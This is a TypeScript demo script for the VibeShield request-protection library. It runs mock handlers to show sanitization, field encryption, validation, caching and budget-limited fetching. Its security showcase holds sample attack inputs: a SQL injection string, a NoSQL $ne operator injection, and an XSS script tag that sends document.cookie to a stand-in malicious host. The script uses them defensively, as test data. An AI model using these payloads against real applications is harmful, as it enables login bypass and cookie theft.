import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { vibeShield, vibeFetch, createBudgetTracker, VibeShieldBudgetError } from '../src/index.js';
import type { VibeFetchOptions } from '../src/index.js';
import { performance } from 'perf_hooks';

// ==========================================
// 1. MOCK HANDLERS FOR SECURITY SHOWCASE
// ==========================================

async function mockNoviceHandler(req: Request): Promise<Response> {
  try {
    const body = await req.json();
    return new Response(JSON.stringify({ status: 'success', data: body }), {
      headers: { 'Content-Type': 'application/json' }
    });
  } catch (e: any) {
    return new Response(JSON.stringify({ error: e.message }), { status: 500 });
  }
}

// Wrap the novice handler in vibeShield
const protectedHandler = vibeShield(mockNoviceHandler);

async function runSecurityShowcase() {
  console.log('\n=============================================================');
  console.log('🕵️ VIBESHIELD SECURITY SANITIZATION SHOWCASE');
  console.log('=============================================================\n');

  // Payload A: SQL Injection
  const sqliBody = { username: "admin' OR '1'='1" };
  const sqliReq = () => new Request('http://localhost/login', {
    method: 'POST',
    body: JSON.stringify(sqliBody),
    headers: { 'Content-Type': 'application/json' }
  });

  console.log('--- CASE A: SQL INJECTION ---');
  console.log('(Text is not rewritten: a quote is valid data. SQL safety comes from parameterized queries.)');
  console.log('Raw Payload sent:', JSON.stringify(sqliBody));
  
  const rawSqliRes = await mockNoviceHandler(sqliReq());
  console.log('Before VibeShield:', await rawSqliRes.text());
  
  const protectedSqliRes = await protectedHandler(sqliReq());
  console.log('After VibeShield: ', await protectedSqliRes.text());
  console.log();

  // Payload B: NoSQL Injection
  const nosqliBody = { password: { $ne: 'admin' } };
  const nosqliReq = () => new Request('http://localhost/login', {
    method: 'POST',
    body: JSON.stringify(nosqliBody),
    headers: { 'Content-Type': 'application/json' }
  });

  console.log('--- CASE B: NOSQL INJECTION ---');
  console.log('Raw Payload sent:', JSON.stringify(nosqliBody));
  
  const rawNosqliRes = await mockNoviceHandler(nosqliReq());
  console.log('Before VibeShield:', await rawNosqliRes.text());
  
  const protectedNosqliRes = await protectedHandler(nosqliReq());
  console.log('After VibeShield: ', await protectedNosqliRes.text());
  console.log();

  // Payload C: Cross-Site Scripting (XSS)
  const xssBody = { comment: "<script>fetch('malicious-site.com?cookie=' + document.cookie)</script>Nice post!" };
  const xssReq = () => new Request('http://localhost/comment', {
    method: 'POST',
    body: JSON.stringify(xssBody),
    headers: { 'Content-Type': 'application/json' }
  });

  console.log('--- CASE C: XSS ATTACK ---');
  console.log('Raw Payload sent:', JSON.stringify(xssBody));
  
  const rawXssRes = await mockNoviceHandler(xssReq());
  console.log('Before VibeShield:', await rawXssRes.text());
  
  const protectedXssRes = await protectedHandler(xssReq());
  console.log('After VibeShield: ', await protectedXssRes.text());
  console.log();
}

// ==========================================
// 2. MOCK HANDLERS FOR CRYPTOGRAPHY SHOWCASE
// ==========================================

async function mockDatabaseHandler(req: Request): Promise<Response> {
  const body = await req.json();
  console.log('  [DB/Handler Memory View]:', JSON.stringify(body)); // Proves memory only contains cipher-text
  return new Response(JSON.stringify({ status: 'success', data: body }), {
    headers: { 'Content-Type': 'application/json' }
  });
}

const cryptoProtectedHandler = vibeShield(mockDatabaseHandler, {
  crypto: {
    secretKey: 'showcase_super_secret_encryption_key',
    encryptFields: ['creditCard', 'ssn']
  }
});

async function runCryptoShowcase() {
  console.log('=============================================================');
  console.log('🔐 VIBESHIELD TRANSPARENT FIELD ENCRYPTION SHOWCASE');
  console.log('=============================================================\n');

  const sensitiveBody = { 
    user: "John Doe", 
    ssn: "999-88-7777",
    creditCard: "4111-2222-3333-4444" 
  };
  
  const req = () => new Request('http://localhost/checkout', {
    method: 'POST',
    body: JSON.stringify(sensitiveBody),
    headers: { 'Content-Type': 'application/json' }
  });

  console.log('--- FIELD-LEVEL ENCRYPTION ---');
  console.log('Client Payload Sent:', JSON.stringify(sensitiveBody));
  
  console.log('\nExecuting VibeShield Protected Endpoint...');
  const res = await cryptoProtectedHandler(req());
  
  console.log('\nClient Response Received (Decrypted):', await res.text());
  console.log();
}

// ==========================================
// 3. MOCK HANDLERS FOR VALIDATION & LOGGING
// ==========================================

async function slowHandler(req: Request): Promise<Response> {
  const body = await req.json();
  await new Promise(resolve => setTimeout(resolve, 600)); // 600ms delay
  return new Response(JSON.stringify({ status: 'success', data: body }), {
    headers: { 'Content-Type': 'application/json' }
  });
}

const validationProtectedHandler = vibeShield(slowHandler, {
  validationSchema: {
    user: {
      type: 'object',
      required: true,
      schema: {
        profile: {
          type: 'object',
          required: true,
          schema: {
            email: { type: 'string', required: true, format: 'email' }
          }
        }
      }
    },
    cart: {
      type: 'object',
      schema: {
        items: {
          type: 'array',
          elementSchema: {
            type: 'object',
            schema: {
              quantity: { type: 'number', min: 1 }
            }
          }
        }
      }
    }
  },
  logging: {
    audit: true,
    performanceThresholdMs: 500
  }
});

async function runValidationLoggingShowcase() {
  console.log('=============================================================');
  console.log('✅ VIBESHIELD VALIDATION & ⏱️ AUDIT LOGGING SHOWCASE');
  console.log('=============================================================\n');

  console.log('--- CASE A: DEEP VALIDATION REJECTION (400 BAD REQUEST) ---');
  const invalidBody = {
    user: { profile: { email: "not-an-email" } },
    cart: { items: [{ quantity: 0 }] }
  };
  const invalidReq = () => new Request('http://localhost/register', {
    method: 'POST', body: JSON.stringify(invalidBody), headers: { 'Content-Type': 'application/json' }
  });

  console.log('Client Payload Sent:', JSON.stringify(invalidBody));
  const invalidRes = await validationProtectedHandler(invalidReq());
  console.log('Response Received:', await invalidRes.text());
  console.log();

  console.log('--- CASE B: SLOW ROUTE EXECUTION (PERFORMANCE WARNING) ---');
  const validBody = {
    user: { profile: { email: "user@example.com" } },
    cart: { items: [{ quantity: 2 }] }
  };
  const validReq = () => new Request('http://localhost/register', {
    method: 'POST', body: JSON.stringify(validBody), headers: { 'Content-Type': 'application/json' }
  });
  
  console.log('Client Payload Sent:', JSON.stringify(validBody));
  console.log('(Simulating 600ms delay... watch for the warning)');
  const validRes = await validationProtectedHandler(validReq());
  console.log('Response Received:', await validRes.text());
  console.log();
}

// ==========================================
// 4. MOCK HANDLERS FOR PERFORMANCE BENCHMARK
// ==========================================

let dbQueryCount = 0;

// Simulates a heavy database query taking 2ms
async function heavyDatabaseHandler(req: Request): Promise<Response> {
  dbQueryCount++;
  await new Promise(resolve => setTimeout(resolve, 2));
  return new Response(JSON.stringify({ status: 'ok', data: 'heavy-query-results', queryNumber: dbQueryCount }), {
    headers: { 'Content-Type': 'application/json' }
  });
}

// Wrap for cache testing
const cachedHandler = vibeShield(heavyDatabaseHandler, {
  cache: { enabled: true, ttl: 10 }
});

async function runPerformanceBenchmark() {
  console.log('=============================================================');
  console.log('🚀 VIBESHIELD PERFORMANCE BENCHMARK (1,000 REQUESTS)');
  console.log('=============================================================\n');

  const req = () => new Request('http://localhost/api/heavy-data', { method: 'GET' });
  const iterations = 1000;

  // --- Benchmark 1: Without Cache ---
  console.log(`Running ${iterations} requests WITHOUT cache...`);
  dbQueryCount = 0;
  const startNoCache = performance.now();
  for (let i = 0; i < iterations; i++) {
    const res = await heavyDatabaseHandler(req());
    await res.text(); // consume body
  }
  const endNoCache = performance.now();
  const durationNoCache = endNoCache - startNoCache;
  const queriesNoCache = dbQueryCount;

  console.log(`Finished. Duration: ${durationNoCache.toFixed(2)} ms`);
  console.log(`Total Database Queries Executed: ${queriesNoCache}\n`);

  // --- Benchmark 2: With VibeShield In-Memory Cache ---
  console.log(`Running ${iterations} requests WITH VibeShield Cache...`);
  dbQueryCount = 0;
  
  const startCache = performance.now();
  
  // First request populates the cache: the entry is stored once the body was read to the end
  const firstRes = await cachedHandler(req());
  await firstRes.text();
  
  // Blast remaining 999 requests
  for (let i = 1; i < iterations; i++) {
    const res = await cachedHandler(req());
    await res.text();
  }
  const endCache = performance.now();
  const durationCache = endCache - startCache;
  const queriesCache = dbQueryCount;

  console.log(`Finished. Duration: ${durationCache.toFixed(2)} ms`);
  console.log(`Total Database Queries Executed: ${queriesCache}\n`);

  // --- Calculations ---
  const latencyReduction = ((durationNoCache - durationCache) / durationNoCache) * 100;
  const averageLatencyNoCache = durationNoCache / iterations;
  const averageLatencyCache = durationCache / iterations;

  console.log('=============================================================');
  console.log('📊 BENCHMARK SUMMARY RESULTS');
  console.log('=============================================================');
  console.log(`Without Cache Duration: ${durationNoCache.toFixed(2)} ms (Avg: ${averageLatencyNoCache.toFixed(4)} ms/req)`);
  console.log(`With VibeShield Cache:  ${durationCache.toFixed(2)} ms (Avg: ${averageLatencyCache.toFixed(4)} ms/req)`);
  console.log(`Performance Speedup:    ${(durationNoCache / durationCache).toFixed(1)}x faster`);
  console.log(`Database Latency Cut:   ${latencyReduction.toFixed(2)}% reduction`);
  console.log(`Database Load Relieved: ${(((queriesNoCache - queriesCache) / queriesNoCache) * 100).toFixed(2)}% fewer queries`);
  console.log('Note: the handler is a synthetic 2 ms sleep. This shows what a cache hit saves, not the overhead of VibeShield itself, and not a benchmark.');
  console.log('=============================================================\n');
}

// ==========================================
// 5. VIBEBUDGETER FINANCIAL SHIELD SHOWCASE
// ==========================================
async function runVibeBudgeterShowcase() {
  console.log('=============================================================');
  console.log('💸 VIBESHIELD VIBEBUDGETER (FINANCIAL SHIELD) SHOWCASE');
  console.log('=============================================================\n');

  // A real loopback server stands in for the paid API, so every "Success" below is a real HTTP round trip
  // and every "Blocked" is a budget decision. Loopback is reachable only because it is allow-listed.
  const upstream = createServer((_req, res) => {
    res.setHeader('content-type', 'application/json');
    res.end(JSON.stringify({ usage: { total_tokens: 12 } }));
  });
  await new Promise<void>(resolve => upstream.listen(0, '127.0.0.1', resolve));
  const endpoint = `http://127.0.0.1:${(upstream.address() as AddressInfo).port}/v1/chat`;

  // The showcase gets its own tracker so that running it again starts from zero. Without `tracker`,
  // budgets are found by `name` (or by their limit values) and keep counting for the whole process.
  const budget = { enabled: true, maxDailyRequests: 5 }; // Hard cutoff at 5 external API calls
  const fetchOptions: VibeFetchOptions = {
    budget: { ...budget, tracker: createBudgetTracker(budget) },
    ssrf: { allowHosts: ['127.0.0.1'] }
  };

  console.log('Simulating a rapid loop of 10 external AI API calls...');
  console.log('VibeBudgeter Limit: 5 requests max\n');

  let successfulCalls = 0;
  let blockedCalls = 0;
  let failedCalls = 0;

  for (let i = 1; i <= 10; i++) {
    try {
      const response = await vibeFetch(endpoint, undefined, fetchOptions);
      await response.text();
      successfulCalls++;
      console.log(`[Call ${i}] ✅ Success (HTTP ${response.status}, under budget)`);
    } catch (e: any) {
      if (e instanceof VibeShieldBudgetError) {
        blockedCalls++;
        console.log(`[Call ${i}] ❌ Blocked: ${e.message}`);
      } else {
        failedCalls++;
        console.log(`[Call ${i}] ⚠️ Failed (not a budget block): ${e.message}`);
      }
    }
  }

  console.log(`\nSummary: ${successfulCalls} calls succeeded, ${blockedCalls} calls blocked by the budget, ${failedCalls} failed.`);

  // Without the allow-list the same loopback URL never leaves the process.
  try {
    await vibeFetch(endpoint);
  } catch (e: any) {
    console.log(`SSRF check (default policy): ${e.message}`);
  }

  await new Promise(resolve => upstream.close(resolve));
  console.log();
}

// Run the suite
async function main() {
  await runSecurityShowcase();
  await runCryptoShowcase();
  await runValidationLoggingShowcase();
  await runPerformanceBenchmark();
  await runVibeBudgeterShowcase();
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});
